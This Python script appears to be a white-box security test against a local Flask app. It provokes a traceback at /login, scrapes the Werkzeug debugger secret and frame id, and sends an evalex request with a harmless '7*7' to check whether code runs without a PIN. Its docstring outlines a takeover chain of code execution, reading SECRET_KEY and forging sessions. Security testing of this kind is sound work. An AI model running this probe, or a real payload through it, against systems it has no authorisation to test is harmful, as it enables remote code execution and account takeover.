"""
White-box test 05 - Attempt Werkzeug debugger code execution (evalex), fresh.

Goal: determine whether the exposed debugger console will execute code WITHOUT a
PIN. If it does, that is remote code execution -> read SECRET_KEY -> forge any
session -> full account takeover. If it demands a PIN, code-exec is gated and
debug mode is not (by itself, remotely) an account-takeover path.

Steps:
  1. Trigger a FRESH traceback via /login with an existing email + overlong
     password (bcrypt.checkpw raises; fires before any failed-attempt update, so
     the account is not locked/mutated).
  2. Parse the current debugger SECRET and a frame id from that traceback.
  3. Issue the debugger evalex request with a harmless command (7*7).
  4. Report whether it executed, demanded a PIN, or was not intercepted.

No .env/DB read, no Mailpit. CSRF obtained legitimately from the login page.
"""
import re
import sys
import urllib.request
import urllib.error
import urllib.parse
import http.cookiejar

BASE = "http://127.0.0.1:5000"
EXISTING_EMAIL = sys.argv[1] if len(sys.argv) > 1 else "ov@e.com"


def main():
    cj = http.cookiejar.CookieJar()
    opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj))

    with opener.open(BASE + "/login") as resp:
        html = resp.read().decode("utf-8", "replace")
    csrf = re.search(r'name="csrf_token"[^>]*value="([^"]+)"', html).group(1)

    data = urllib.parse.urlencode({
        "csrf_token": csrf, "email": EXISTING_EMAIL, "password": "A" * 100,
    }).encode()
    req = urllib.request.Request(BASE + "/login", data=data, method="POST")
    try:
        with opener.open(req) as resp:
            tb = resp.read().decode("utf-8", "replace")
            status = resp.status
    except urllib.error.HTTPError as e:
        status = e.code
        tb = e.read().decode("utf-8", "replace")

    if status != 500:
        print(f"Expected 500 to get a traceback, got {status}. Aborting.")
        sys.exit(2)

    secret = re.search(r'SECRET = "([^"]+)"', tb)
    frame = re.search(r'id="frame-(\d+)"', tb)
    if not secret or not frame:
        print("Could not parse debugger SECRET/frame from fresh traceback.")
        sys.exit(2)
    secret, frame = secret.group(1), frame.group(1)
    print(f"Fresh traceback captured. SECRET={secret}  frame={frame}")

    qs = urllib.parse.urlencode({
        "__debugger__": "yes", "cmd": "7*7", "frm": frame, "s": secret,
    })
    evalex = urllib.request.Request(BASE + "/?" + qs)
    try:
        with opener.open(evalex) as resp:
            out = resp.read().decode("utf-8", "replace")
            est = resp.status
    except urllib.error.HTTPError as e:
        est = e.code
        out = e.read().decode("utf-8", "replace")

    print("evalex HTTP:", est)
    executed = "49" in out and "<" not in out.strip()[:4]
    needs_pin = ("pin" in out.lower() and "console" in out.lower()) or "Enter the PIN" in out or '"49"' not in out and "49" not in out
    print("-" * 70)
    if "49" in out and len(out) < 50:
        print("RESULT: CODE EXECUTED WITHOUT PIN -> REMOTE CODE EXECUTION")
        print("output:", repr(out))
    elif "pin" in out.lower() or "PIN" in out:
        print("RESULT: debugger demanded a PIN -> code-exec gated (no RCE)")
        print("snippet:", repr(out[:200]))
    else:
        print("RESULT: evalex not honored (stale/secret mismatch or not intercepted)")
        print("snippet:", repr(out[:200]))


if __name__ == "__main__":
    main()
